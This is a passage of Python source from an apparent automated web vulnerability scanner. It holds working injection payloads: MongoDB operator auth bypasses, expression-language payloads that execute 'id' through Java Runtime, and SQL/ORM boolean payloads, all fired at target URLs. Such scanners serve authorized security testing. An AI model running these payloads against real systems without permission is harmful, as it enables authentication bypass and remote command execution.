                                if sqli_marker in r2.text:
                                    self._add_finding(findings, type='Second-Order SQL Injection', param=field,
                                        payload=f'Stored: {payload}',
                                        evidence=f'Marker "{sqli_marker}" found on {display_url} after POST to {target}',
                                        url=display_url, confidence='high', severity='CRITICAL')
                                    break
                            except:
                                continue
                        if findings:
                            break
                except:
                    continue
            if findings:
                break
        return findings

    def _nosql_mongodb_deep(self, url, params):
        findings = []
        base = url.split('?')[0] if '?' in url else url
        auth_payloads = [
            'username[$ne]=&password[$ne]=',
            'username[$regex]=.*&password[$regex]=.*',
            'username[$gt]=&password[$gt]=',
            'username[$where]=1&password[$where]=1',
        ]
        for payload in auth_payloads:
            try:
                test_url = f"{base}?{payload}"
                resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                if resp.status_code == 200 and len(resp.text) > 100:
                    body_lower = resp.text.lower()
                    if any(kw in body_lower for kw in ['welcome', 'dashboard', 'profile', 'login successful',
                                                        'authenticated', 'success', 'user data']):
                        self._add_finding(findings, type='NoSQL Injection (MongoDB Deep)', param='query',
                            payload=payload,
                            evidence=f'Auth bypass via MongoDB operators: status {resp.status_code}, {len(resp.text)}b response',
                            url=test_url, confidence='high', severity='CRITICAL')
                        break
            except:
                continue
        json_payloads = [
            {"$where": "this.password.length > 0"},
            {"$ne": ""},
            {"$regex": ".*"},
            {"$gt": ""},
        ]
        for param in params[:3]:
            for jp in json_payloads:
                try:
                    resp = self.session.post(base, json={param: jp, 'password': jp},
                        timeout=self.timeout, verify=False)
                    if resp.status_code == 200 and len(resp.text) > 100:
                        self._add_finding(findings, type='NoSQL Injection (MongoDB JSON)', param=param,
                            payload=str(jp),
                            evidence=f'JSON payload with {list(jp.keys())[0]} operator returned data',
                            url=base, confidence='high', severity='CRITICAL')
                        break
                except:
                    continue
            if findings:
                break
        return findings

    def _expression_language_injection(self, url, params):
        findings = []
        el_payloads = [
            '${7*7}',
            '#{7*7}',
            '${T(java.lang.Runtime).getRuntime().exec("id")}',
            '#{T(java.lang.Runtime).getRuntime().exec("id")}',
            '%{7*7}',
            '${%25{7*7}}',
            '@org.my.Test@run()',
            '"".getClass().forName("java.lang.Runtime")',
        ]
        base = url.split('?')[0] if '?' in url else url
        for param in params[:5]:
            for payload in el_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text
                    if '49' in text and payload not in text:
                        self._add_finding(findings, type='Expression Language Injection', param=param,
                            payload=payload,
                            evidence=f'7*7=49 evaluated in response - EL processing confirmed',
                            url=test_url, confidence='high', severity='CRITICAL')
                        break
                    error_indicators = ['ExpressionParser', 'MethodInvocation', 'SpelEvaluation',
                                        'ognl', 'OgnlException', 'MethodFailedException',
                                        'javax.el', 'com.sun.el', 'freemarker.core',
                                        'org.apache.el', 'org.apache.velocity']
                    for indicator in error_indicators:
                        if indicator.lower() in text.lower():
                            self._add_finding(findings, type='Expression Language Injection (Error)', param=param,
                                payload=payload,
                                evidence=f'EL-related error "{indicator}" in response',
                                url=test_url, confidence='high', severity='CRITICAL')
                            break
                    if findings:
                        break
                except:
                    continue
            if findings:
                break
        return findings

    def _orm_injection(self, url, params):
        findings = []
        true_payloads = [
            "' OR 1=1--",
            "' OR '1'='1",
            "admin' OR '1'='1'--",
        ]
        false_payloads = [
            "' OR 1=2--",
            "' OR '1'='2",
            "admin' OR '1'='2'--",
        ]
        hql_error_patterns = [
            r'(?i)QueryException',
            r'(?i)unexpected AST',
            r'(?i)ANTLR',
            r'(?i)org\.hibernate',
            r'(?i)javax\.persistence',
            r'(?i)unexpected token',
            r'(?i)unexpected char',
        ]
        base = url.split('?')[0] if '?' in url else url
        for param in params[:4]:
            for i, (true_p, false_p) in enumerate(zip(true_payloads, false_payloads)):
                try:
                    true_url = f"{base}?{param}={quote(true_p)}"
                    false_url = f"{base}?{param}={quote(false_p)}"
                    r_true = self.session.get(true_url, timeout=self.timeout, verify=False)
                    r_false = self.session.get(false_url, timeout=self.timeout, verify=False)
                    if abs(len(r_true.text) - len(r_false.text)) > 30 or r_true.status_code != r_false.status_code:
                        self._add_finding(findings, type='ORM Injection', param=param,
                            payload=f'{true_p} vs {false_p}',
                            evidence=f'Boolean diff: {abs(len(r_true.text)-len(r_false.text))}b, status: {r_true.status_code} vs {r_false.status_code}',
                            url=base, confidence='high', severity='CRITICAL')
                        break
                    for pattern in hql_error_patterns:
                        if re.search(pattern, r_true.text) or re.search(pattern, r_false.text):
                            self._add_finding(findings, type='ORM Injection (HQL Error)', param=param,
                                payload=true_p,
                                evidence=f'HQL-specific error pattern matched: {pattern}',
                                url=true_url, confidence='high', severity='CRITICAL')
                            break
                    if findings:
                        break
                except:
                    continue
            if findings:
                break
        return findings

    def test_all_payloads(self, url: str, params: list) -> list:
        all_findings = []

        tests = [
            ('SQL Injection', self.test_sql_injection),
            ('XSS', self.test_xss),
            ('Command Injection', self.test_command_injection),
            ('SSTI', self.test_ssti),
            ('LFI', self.test_lfi),
            ('SSRF', self.test_ssrf),
            ('Open Redirect', self.test_open_redirect),
            ('XXE', self.test_xxe),
            ('NoSQL Injection', self.test_nosqli),
            ('LDAP Injection', self.test_ldapi),
            ('XPath Injection', self.test_xpathi),
            ('CRLF Injection', self.test_crlf),
            ('Prototype Pollution', self.test_prototype_pollution),
            ('Race Condition', self.test_race_condition),
            ('Unicode Normalization Bypass', self.test_unicode_normalization_bypass),
            ('HTTP Method Override', self.test_http_method_override),
            ('Multipart Boundary Injection', self.test_multipart_boundary_injection),
            ('YAML Deserialization', self.test_yaml_deserialization),
            ('JSON Comment Injection', self.test_json_comment_injection),
            ('CSV Injection', self.test_csv_injection),
            ('OData Injection', self.test_odata_injection),
            ('Host Header Injection', self.test_host_header_injection),
            ('all', self._check_nosql_cassandra_injection),
            ('all', self._check_nosql_couchdb_injection),
            ('all', self._check_jndi_injection),
            ('all', self._check_dns_rebinding),
            ('all', self._check_ldap_injection),
            ('all', self._check_xpath_injection),
            ('all', self._check_xslt_injection),
            ('all', self._check_http_smuggling_content_type),
            ('all', self._blind_time_based_sqli),
            ('all', self._second_order_sqli),
            ('all', self._nosql_mongodb_deep),
            ('all', self._expression_language_injection),
            ('all', self._orm_injection),
        ]

        if self.custom_payloads:
            for payload in self.custom_payloads:
                for param in params:
                    try:
                        base = url.split('?')[0] if '?' in url else url
                        test_url = f"{base}?{param}={quote(payload)}"
                        r = self.session.get(test_url, timeout=self.timeout, verify=False)
                        if 'error' in r.text.lower() or 'exception' in r.text.lower() or r.status_code >= 500:
                            all_findings.append({
                                'type': 'Potential Injection (Custom AI Payload)',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Error or 500 status code triggered by AI payload: HTTP {r.status_code}',
                                'url': test_url,
                                'confidence': 'low',
                            })
                    except:
                        pass

        # Resilient pool: 3 workers, per-module 25s cap, suite 90s cap — workers drop
        # hung items instead of holding the pool (see injection_resilience.py).
        all_findings.extend(
            run_injection_test_suite(
                self,
                url,
                params,
                tests,
                max_workers=3,
                suite_timeout=90.0,
                per_test_timeout=25.0,
            )
        )

        if not self._breaker.is_open(url, module='HTTP Smuggling'):
            try:
                smuggling = self.test_smuggling(url)
                all_findings.extend(smuggling)
            except Exception:
                pass

        return all_findings
